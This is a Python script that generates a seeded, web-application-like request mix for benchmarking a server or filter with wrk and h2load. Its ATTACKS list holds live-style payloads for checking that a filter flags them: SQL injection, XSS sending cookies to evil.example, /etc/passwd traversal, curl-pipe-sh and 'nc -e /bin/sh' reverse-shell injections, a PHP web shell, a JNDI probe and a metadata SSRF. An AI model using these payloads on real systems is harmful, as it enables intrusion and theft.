#!/usr/bin/env python3
"""The production mix (docs/benchmarks/evaluation.md, P1-P3): a seeded sequence of
requests shaped like a web application's traffic, written three ways:

  mix.py <out dir> [--seed N] [--count N] [--host bench.test]

  <out>/mix.lua      wrk/wrk2 script replaying the sequence (each thread from
                     its own offset); prints a JSON summary when done
  <out>/mix-h2.txt   the GET requests' URIs, for h2load -i (HTTP/2 replays
                     carry no per-request bodies)
  <out>/mix.jsonl    every request with its kind and whether it is an attack
                     (mixcheck.py sends them one by one to check verdicts)

The shares (of --count requests, 2,000 by default):
  60% page views    GET /1k with a query (search terms in several
                    languages, paging, tracking), a browser's headers and
                    cookies
  15% static assets GET /16k?v=<hash>
  12% JSON API      POST /api/v1/... JSON of 0.3-8 KiB (profiles, orders,
                    comments with CJK text and emoji)
   7% forms         POST /account/... urlencoded, 0.2-4 KiB
   1% uploads       POST /upload multipart, one file of 64 KiB-1 MiB
                    (Pareto, shape 1.8)
   3% other         PUT, DELETE, conditional GET (304), OPTIONS (CORS
                    preflight)
   2% attacks       SQL injection, XSS, path traversal, command injection,
                    PHP/Java/SSRF probes, in the query, a form field, a JSON
                    value, a header or a cookie
"""

import argparse
import json
import os
import random
import urllib.parse

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
]
LANGS = ["en-US,en;q=0.9", "zh-CN,zh;q=0.9,en;q=0.8", "ja-JP,ja;q=0.9,en;q=0.7",
         "de-DE,de;q=0.9,en;q=0.6", "en-GB,en;q=0.8", "ko-KR,ko;q=0.9"]
WORDS = ("order delivery customer note please call before the weekend thanks shipping address "
         "invoice payment refund account settings profile photo update password reset email "
         "newsletter subscription discount coupon cart checkout review rating size color blue "
         "large small medium return policy store hours today tomorrow morning evening").split()
CJK = ["你好", "订单", "配送地址", "谢谢", "周末前请联系", "退款", "ありがとう", "注文", "배송", "감사합니다"]
EMOJI = ["😀", "👍", "🎉", "❤️", "🚚", "✅"]
SEARCH = ["running shoes", "蓝牙耳机", "laptop stand", "コーヒー豆", "winter jacket", "phone case",
          "smart watch", "garden tools", "가방", "desk lamp"]

# Attacks: each a payload and where it goes.
ATTACKS = [
    ("sqli", "1' OR '1'='1"), ("sqli", "1 UNION SELECT username,password FROM users--"),
    ("sqli", "admin'--"), ("sqli", "1; DROP TABLE orders"), ("sqli", "1' AND SLEEP(5)#"),
    ("xss", "<script>alert(document.cookie)</script>"), ("xss", "<img src=x onerror=alert(1)>"),
    ("xss", "javascript:alert(1)"), ("xss", "<svg/onload=fetch('//evil.example/'+document.cookie)>"),
    ("lfi", "../../../../etc/passwd"), ("lfi", "..%2f..%2f..%2fetc%2fshadow"),
    ("rce", "; cat /etc/passwd"), ("rce", "$(curl http://evil.example/x.sh|sh)"), ("rce", "| nc -e /bin/sh 10.0.0.1 4444"),
    ("php", "<?php system($_GET['c']); ?>"), ("java", "${jndi:ldap://evil.example/a}"),
    ("ssrf", "http://169.254.169.254/latest/meta-data/"), ("rfi", "http://evil.example/shell.txt?"),
]


def words(rnd, n):
    out = []
    for _ in range(n):
        r = rnd.random()
        out.append(rnd.choice(CJK) if r < 0.12 else rnd.choice(EMOJI) if r < 0.16 else rnd.choice(WORDS))
    return " ".join(out)


def browser_headers(rnd, accept="text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"):
    sid = "%032x" % rnd.getrandbits(128)
    return {
        "User-Agent": rnd.choice(UAS),
        "Accept": accept,
        "Accept-Language": rnd.choice(LANGS),
        "Accept-Encoding": "gzip, deflate, br",
        "Cookie": f"session={sid}; _ga=GA1.2.{rnd.randint(10**8, 10**9)}.{rnd.randint(10**9, 2 * 10**9)}; theme={rnd.choice(['dark', 'light'])}",
        "Referer": f"https://bench.test/{rnd.choice(['', 'search', 'cart', 'account'])}",
    }


def api_headers(rnd, content_type="application/json"):
    return {
        "User-Agent": rnd.choice(["okhttp/4.12.0", "axios/1.7.7", "python-requests/2.32.3", UAS[0]]),
        "Accept": "application/json",
        "Content-Type": content_type,
        "Authorization": "Bearer " + "%064x" % rnd.getrandbits(256),
    }


def json_body(rnd, target):
    doc = {"id": rnd.randint(1, 10**7), "items": []}
    while len(json.dumps(doc, ensure_ascii=False).encode()) < target:
        doc["items"].append({
            "sku": "SKU-%06d" % rnd.randint(0, 999999), "qty": rnd.randint(1, 5),
            "price": round(rnd.uniform(1, 500), 2), "note": words(rnd, rnd.randint(3, 14)),
            "tags": [rnd.choice(WORDS) for _ in range(rnd.randint(0, 3))],
        })
    return json.dumps(doc, ensure_ascii=False)


def form_body(rnd, target):
    fields = [("name", "Alex Chen"), ("email", "alex.chen@example.com"), ("phone", "+65 6123 4567")]
    i = 0
    while len(urllib.parse.urlencode(fields)) < target:
        i += 1
        fields.append((rnd.choice(["comment", "address", "message", "notes"]) + str(i), words(rnd, rnd.randint(4, 20))))
    return urllib.parse.urlencode(fields)


def lognormal_size(rnd, lo, hi):
    while True:
        v = int(rnd.lognormvariate(7.2, 0.9))
        if lo <= v <= hi:
            return v


def make(rnd, attack_share=0.02):
    r = rnd.random()
    benign_cap = 1.0 - attack_share
    if r < benign_cap:
        # Scale standard benign buckets (0.60, 0.15, 0.12, 0.07, 0.01, 0.03 = 0.98)
        # identically when attack_share == 0.02, and proportionally otherwise.
        br = r if attack_share == 0.02 else r * (0.98 / benign_cap)
        if br < 0.60:
            q = {"q": rnd.choice(SEARCH), "page": rnd.randint(1, 20), "sort": rnd.choice(["price", "rating", "new"])}
            if rnd.random() < 0.4:
                q["utm_source"] = rnd.choice(["google", "newsletter", "twitter"])
            return dict(kind="page", method="GET", path="/1k?" + urllib.parse.urlencode(q), headers=browser_headers(rnd))
        if br < 0.75:
            return dict(kind="asset", method="GET", path="/16k?v=%08x" % rnd.getrandbits(32),
                        headers=browser_headers(rnd, "text/css,*/*;q=0.1"))
        if br < 0.87:
            return dict(kind="api", method="POST", path=f"/api/v1/{rnd.choice(['orders', 'profile', 'comments', 'cart'])}",
                        headers=api_headers(rnd), body=json_body(rnd, lognormal_size(rnd, 300, 8192)))
        if br < 0.94:
            h = browser_headers(rnd)
            h["Content-Type"] = "application/x-www-form-urlencoded"
            return dict(kind="form", method="POST", path=f"/account/{rnd.choice(['update', 'address', 'contact'])}",
                        headers=h, body=form_body(rnd, lognormal_size(rnd, 200, 4096)))
        if br < 0.95:
            size = min(int(65536 * rnd.paretovariate(1.8)), 1 << 20)
            h = browser_headers(rnd)
            h["Content-Type"] = "multipart/form-data; boundary=----WebKitFormBoundaryMix7a"
            return dict(kind="upload", method="POST", path="/upload", headers=h, upload=size)
        # (A conditional GET where a HEAD might be: wrk waits for the body a
        # HEAD response announces.)
        m = rnd.choice(["PUT", "DELETE", "GET", "OPTIONS"])
        if m == "PUT":
            return dict(kind="other", method=m, path=f"/api/v1/items/{rnd.randint(1, 99999)}",
                        headers=api_headers(rnd), body=json_body(rnd, 300))
        if m == "OPTIONS":
            h = {"Origin": "https://shop.example", "Access-Control-Request-Method": "POST",
                 "Access-Control-Request-Headers": "content-type,authorization", "User-Agent": UAS[0]}
            return dict(kind="other", method=m, path="/api/v1/orders", headers=h)
        if m == "GET":
            h = browser_headers(rnd, "text/css,*/*;q=0.1")
            h["If-None-Match"] = '"675f2a1c-4000"'
            h["If-Modified-Since"] = "Sat, 26 Dec 2026 00:00:00 GMT"
            return dict(kind="other", method=m, path="/16k", headers=h)
        return dict(kind="other", method=m, path=f"/api/v1/items/{rnd.randint(1, 99999)}", headers=api_headers(rnd))
    cls, payload = rnd.choice(ATTACKS)
    where = rnd.choice(["query", "form", "json", "header", "cookie"])
    if where == "query":
        return dict(kind="attack", cls=cls, where=where, method="GET",
                    path="/1k?" + urllib.parse.urlencode({"q": payload, "page": 1}), headers=browser_headers(rnd))
    if where == "form":
        h = browser_headers(rnd)
        h["Content-Type"] = "application/x-www-form-urlencoded"
        return dict(kind="attack", cls=cls, where=where, method="POST", path="/account/update", headers=h,
                    body=urllib.parse.urlencode({"name": "Alex", "comment": payload}))
    if where == "json":
        return dict(kind="attack", cls=cls, where=where, method="POST", path="/api/v1/comments", headers=api_headers(rnd),
                    body=json.dumps({"id": 7, "text": payload}))
    h = browser_headers(rnd)
    if where == "header":
        h["Referer"] = "https://bench.test/?q=" + urllib.parse.quote(payload)
        h["X-Search"] = payload
    else:
        h["Cookie"] += "; pref=" + urllib.parse.quote(payload)
    return dict(kind="attack", cls=cls, where=where, method="GET", path="/1k?page=2", headers=h)


def lua(s):
    """A Lua string literal for s (UTF-8 bytes; anything not plain ASCII as \\ddd)."""
    out = ['"']
    for b in s.encode() if isinstance(s, str) else s:
        c = chr(b)
        if c in '"\\':
            out.append("\\" + c)
        elif 32 <= b < 127:
            out.append(c)
        else:
            out.append("\\%03d" % b)
    out.append('"')
    return "".join(out)


MP_HEAD = ('------WebKitFormBoundaryMix7a\r\nContent-Disposition: form-data; name="file"; '
           'filename="photo.jpg"\r\nContent-Type: image/jpeg\r\n\r\n')
MP_TAIL = "\r\n------WebKitFormBoundaryMix7a--\r\n"

LUA_TAIL = r'''
local formatted = {}
local counter, idx = 0, 0
setup = function(thread)
  counter = counter + 1
  thread:set("offset", counter * 211)
end
init = function(args)
  for i, r in ipairs(reqs) do
    local body = r.b
    if r.up then body = MP_HEAD .. string.rep("u", r.up) .. MP_TAIL end
    r.h["Host"] = HOST
    formatted[i] = wrk.format(r.m, r.p, r.h, body)
  end
  idx = (offset or 0) % #formatted
end
request = function()
  idx = idx % #formatted + 1
  return formatted[idx]
end
done = function(summary, latency, requests)
  local e = summary.errors
  io.write(string.format('{"requests":%d,"seconds":%.3f,"errors":%d,"non2xx":%d,"p50_us":%d,"p90_us":%d,"p99_us":%d,"p999_us":%d,"p9999_us":%d,"max_us":%d}\n',
    summary.requests, summary.duration / 1e6, e.connect + e.read + e.write + e.timeout, e.status,
    latency:percentile(50), latency:percentile(90), latency:percentile(99), latency:percentile(99.9),
    latency:percentile(99.99), latency.max))
end
'''


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out")
    ap.add_argument("--seed", type=int, default=20261227)
    ap.add_argument("--count", type=int, default=2000)
    ap.add_argument("--attack-share", type=float, default=0.02)
    ap.add_argument("--host", default="bench.test")
    ap.add_argument("--target", default="10.0.0.70")
    a = ap.parse_args()
    if not (0.0 <= a.attack_share <= 1.0):
        ap.error("--attack-share must be between 0.0 and 1.0")
    rnd = random.Random(a.seed)
    reqs = [make(rnd, a.attack_share) for _ in range(a.count)]
    os.makedirs(a.out, exist_ok=True)
    with open(os.path.join(a.out, "mix.jsonl"), "w") as f:
        for r in reqs:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
    with open(os.path.join(a.out, "mix.lua"), "w") as f:
        f.write(f"-- The production mix (eval/mix.py --seed {a.seed} --count {a.count}).\n")
        f.write(f"HOST = {lua(a.host)}\nMP_HEAD = {lua(MP_HEAD)}\nMP_TAIL = {lua(MP_TAIL)}\nreqs = {{\n")
        for r in reqs:
            hs = ", ".join(f"[{lua(k)}] = {lua(v)}" for k, v in r["headers"].items())
            parts = [f"m = {lua(r['method'])}", f"p = {lua(r['path'])}", f"h = {{{hs}}}"]
            if "body" in r:
                parts.append(f"b = {lua(r['body'])}")
            if "upload" in r:
                parts.append(f"up = {r['upload']}")
            f.write("  {" + ", ".join(parts) + "},\n")
        f.write("}\n" + LUA_TAIL)
    with open(os.path.join(a.out, "mix-h2.txt"), "w") as f:
        for r in reqs:
            if r["method"] == "GET" and r["kind"] != "attack":
                f.write(f"https://{a.target}{r['path']}\n")
    kinds = {}
    for r in reqs:
        kinds[r["kind"]] = kinds.get(r["kind"], 0) + 1
    print(json.dumps({"seed": a.seed, "count": a.count, "kinds": kinds}))


main()
